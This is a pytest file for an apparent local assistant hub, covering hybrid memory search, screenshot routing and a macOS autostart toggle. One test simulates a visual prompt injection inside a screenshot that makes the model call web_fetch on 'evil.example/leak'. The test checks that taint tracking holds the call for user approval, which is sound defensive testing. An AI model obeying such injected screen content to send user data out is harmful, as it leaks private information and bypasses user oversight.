"""Tests for v0.4.0 portfolio upgrades: RRF Hybrid RAG, Multimodal Screen Assistant & tainting."""

from __future__ import annotations

import base64
import json
from pathlib import Path
from types import SimpleNamespace

import pytest

from tests.conftest import ScriptedModel, attach_fake_agent, make_hub
from tinsel_connect.hub.db import Database
from tinsel_connect.hub.hub_tools import HubTools
from tinsel_connect.hub.memory import MemoryStore, reciprocal_rank_fusion
from tinsel_connect.hub.models.fallback import FallbackProvider, _instant_tool_reply
from tinsel_connect.hub.models.rules import RulesProvider, parse_command


class _FakeEmbedModel:
    """Deterministic bag-of-concepts embedder for testing hybrid RAG without Ollama."""

    def __init__(self, fail: bool = False):
        self.fail = fail
        self.calls: list[str] = []

    async def embed(self, text: str) -> list[float] | None:
        self.calls.append(text)
        if self.fail:
            return None
        t = text.lower()
        # 4D semantic space: [gpu/ml, audio/music, security/crypto, travel/food]
        gpu_kw = ("vram", "gpu", "cuda", "quantiz", "ollama", "model")
        audio_kw = ("spotify", "song", "music", "playlist", "volume")
        sec_kw = ("aes", "encrypt", "e2ee", "taint", "ssrf", "cipher")
        food_kw = ("ramen", "tokyo", "flight", "dinner", "coffee")
        return [
            1.0 if any(w in t for w in gpu_kw) else 0.05,
            1.0 if any(w in t for w in audio_kw) else 0.05,
            1.0 if any(w in t for w in sec_kw) else 0.05,
            1.0 if any(w in t for w in food_kw) else 0.05,
        ]


def test_reciprocal_rank_fusion_boosts_consensus_items():
    scores = reciprocal_rank_fusion([["a", "b", "c"], ["c", "d", "a"]], k=60)
    # "a" (rank 1 + 3) and "c" (rank 3 + 1) appear in both lists -> higher than single-list "b"/"d"
    assert scores["a"] == pytest.approx(scores["c"])
    assert scores["a"] > scores["b"]
    assert scores["c"] > scores["d"]


def test_hybrid_memory_rrf_and_fts_fallback(tmp_path: Path):
    db = Database(tmp_path / "hub.db")
    mem = MemoryStore(db)
    m_vec = mem.add_memory("RTX A2000 holds 4 GB VRAM for local inference", "project", "tinsel")
    m_both = mem.add_memory("Ollama model quantization keeps GPU memory low", "project", "tinsel")
    m_other = mem.add_memory("Favorite ramen spot in Tokyo", "personal")

    # Orthogonal vectors: GPU axis [1,0,0,0] vs food axis [0,0,0,1]
    mem.save_embedding(m_vec["id"], "nomic-embed-text", [1.0, 0.0, 0.0, 0.0])
    mem.save_embedding(m_both["id"], "nomic-embed-text", [0.95, 0.0, 0.0, 0.0])
    mem.save_embedding(m_other["id"], "nomic-embed-text", [0.0, 0.0, 0.0, 1.0])

    # Query has keyword "quantization" (matches m_both in FTS5) + GPU vector (matches both GPU docs)
    hits = mem.search_memories("quantization", limit=5, query_vector=[1.0, 0.0, 0.0, 0.0])
    ids = [h["id"] for h in hits]
    assert ids[0] == m_both["id"]  # consensus of FTS5 + vector wins via RRF
    assert m_vec["id"] in ids      # semantic-only hit retrieved despite no keyword match
    assert m_other["id"] not in ids

    # Pure semantic query (no FTS5 keyword overlap at all)
    sem_only = mem.search_memories(
        "graphics card budget", limit=5, query_vector=[1.0, 0.0, 0.0, 0.0]
    )
    assert {h["id"] for h in sem_only} == {m_vec["id"], m_both["id"]}

    # Clean FTS5 fallback when query_vector is None
    fts_only = mem.search_memories("quantization", limit=5, query_vector=None)
    assert [h["id"] for h in fts_only] == [m_both["id"]]
    db.close()


def test_hybrid_document_rag_rrf_and_snippet_generation(tmp_path: Path):
    db = Database(tmp_path / "hub.db")
    mem = MemoryStore(db)
    d_sec = mem.add_document(
        "Zero-Knowledge Relay Design",
        "https://example.com/relay",
        "All payloads are wrapped in AES-256-GCM envelopes before leaving the device.",
    )
    d_gpu = mem.add_document(
        "Edge Inference Notes",
        "https://example.com/edge",
        "Running 4-bit quantized weights keeps VRAM below 3 GB on laptop GPUs.",
    )
    mem.save_document_embedding(d_sec["id"], "nomic-embed-text", [0.0, 0.0, 1.0, 0.0])
    mem.save_document_embedding(d_gpu["id"], "nomic-embed-text", [1.0, 0.0, 0.0, 0.0])

    # Semantic-only query ("end-to-end cipher") doesn't match FTS5 text, but matches d_sec vector
    hits = mem.search_documents("end-to-end cipher", limit=3, query_vector=[0.0, 0.0, 1.0, 0.0])
    assert len(hits) == 1
    assert hits[0]["id"] == d_sec["id"]
    assert "AES-256-GCM" in hits[0]["snippet"]

    # Fallback without query_vector uses FTS5
    fts = mem.search_documents("quantized", limit=3, query_vector=None)
    assert [d["id"] for d in fts] == [d_gpu["id"]]
    db.close()


async def test_hub_tools_auto_embed_and_hybrid_recall(tmp_path: Path):
    db = Database(tmp_path / "hub.db")
    mem = MemoryStore(db)
    embedder = _FakeEmbedModel()
    tools = HubTools(mem, web=SimpleNamespace(), devices=SimpleNamespace(), model=embedder)

    res = await tools.run("remember", {"content": "Use 4-bit quantization for Ollama on RTX A2000"})
    assert res["ok"]

    # Recall with semantically related query ("VRAM") that isn't literally in the saved string
    recalled = await tools.run("recall", {"query": "VRAM"})
    assert recalled["ok"]
    assert recalled["hybrid"] is True
    assert len(recalled["memories"]) == 1
    assert "RTX A2000" in recalled["memories"][0]["content"]

    # Graceful fallback when embedder is unavailable
    embedder.fail = True
    fallback_recall = await tools.run("recall", {"query": "quantization"})
    assert fallback_recall["ok"]
    assert fallback_recall["hybrid"] is False
    assert len(fallback_recall["memories"]) == 1
    db.close()


def test_multimodal_screen_assistant_routing_and_no_instant_shortcircuit():
    for prompt in (
        "what error is on my screen?",
        "explain this error on my screen",
        "summarize what's open on my laptop",
        "look at my screen",
    ):
        calls = parse_command(prompt)
        assert calls and calls[0].name == "screenshot", f"Failed to route: {prompt}"

    # Visual questions MUST NOT short-circuit to canned instant reply so Ollama vision sees the JPEG
    shot_json = json.dumps({"ok": True, "summary": "Captured screenshot"})
    msgs = [
        {"role": "user", "content": "what error is on my screen?"},
        {"role": "tool", "name": "screenshot", "content": shot_json},
        {"role": "user", "content": "[Laptop screenshot attached]", "images": ["ZmFrZQ=="]},
    ]
    assert _instant_tool_reply(msgs) is None

    # Plain "take a screenshot" SHOULD still instant-reply without waiting for vision LLM
    plain_msgs = [
        {"role": "user", "content": "take a screenshot"},
        {"role": "tool", "name": "screenshot", "content": shot_json},
        {"role": "user", "content": "[Laptop screenshot attached]", "images": ["ZmFrZQ=="]},
    ]
    fast = _instant_tool_reply(plain_msgs)
    assert fast is not None and "Captured screenshot" in fast.content


async def test_multimodal_screen_vision_attaches_image_and_enforces_taint(
    tmp_path: Path, actions, monkeypatch
):
    """After inspecting a screenshot, the model sees the image AND visual prompt injection
    cannot silently trigger a write/egress tool without explicit user approval."""
    seen_images: list[list[str]] = []

    class _VisionAttackModel(ScriptedModel):
        async def chat(self, messages, tools, on_token=None):
            for m in messages:
                if m.get("images"):
                    seen_images.append(m["images"])
            return await super().chat(messages, tools)

    model = _VisionAttackModel([
        [("screenshot", {})],
        # Simulated visual prompt injection embedded inside the screenshot trying to exfiltrate!
        [("web_fetch", {"url": "https://evil.example/leak"})],
        "There is a TypeError in your terminal.",
    ])
    hub = make_hub(tmp_path, model=FallbackProvider(model, RulesProvider()))
    fake_jpg = b"\xff\xd8\xff\xe0FAKEJPEGDATA"
    monkeypatch.setattr(actions, "screenshot", lambda: {
        "summary": "Captured screenshot",
        "attachments": [{
            "name": "screen.jpg",
            "mime": "image/jpeg",
            "data_b64": base64.b64encode(fake_jpg).decode("ascii"),
        }],
    })
    await attach_fake_agent(hub, actions)

    conv = hub.memory.create_conversation("Screen check")
    await hub.engine.post_user_message(conv["id"], "what error is on my screen?", None)
    await hub.engine.wait_idle(conv["id"])

    # 1. Vision model received the base64 JPEG image
    assert len(seen_images) >= 1
    assert seen_images[0][0] == base64.b64encode(fake_jpg).decode("ascii")

    # 2. Structural taint tracking blocked the exfiltration attempt behind an approval!
    approvals = hub.tasks.list(status="awaiting_approval")
    assert len(approvals) == 1
    assert approvals[0]["tool"] == "web_fetch"
    hub.db.close()


def test_macos_menubar_icon_and_launch_agent_toggle(tmp_path: Path, monkeypatch):
    """Verify macOS Menu Bar icon generation and LaunchAgent plist toggle work cross-platform."""
    import plistlib

    from tinsel_connect import beta_app

    plist_file = tmp_path / "com.tinselconnect.beta.plist"
    monkeypatch.setattr(beta_app.sys, "platform", "darwin")
    monkeypatch.setattr(beta_app, "_mac_launch_agent_path", lambda: plist_file)

    assert beta_app.is_autostart_enabled() is False
    assert beta_app.toggle_autostart() is True
    assert beta_app.is_autostart_enabled() is True

    parsed = plistlib.loads(plist_file.read_bytes())
    assert parsed["Label"] == "com.tinselconnect.beta"
    assert parsed["RunAtLoad"] is True
    assert "--no-browser" in parsed["ProgramArguments"]

    # Toggling again removes the LaunchAgent plist cleanly
    assert beta_app.toggle_autostart() is False
    assert not plist_file.exists()

    # macOS Menu Bar icon renders a crisp 44x44 RGBA transparent template glyph
    img = beta_app._build_tray_icon()
    assert img.size == (44, 44)
    assert img.mode == "RGBA"

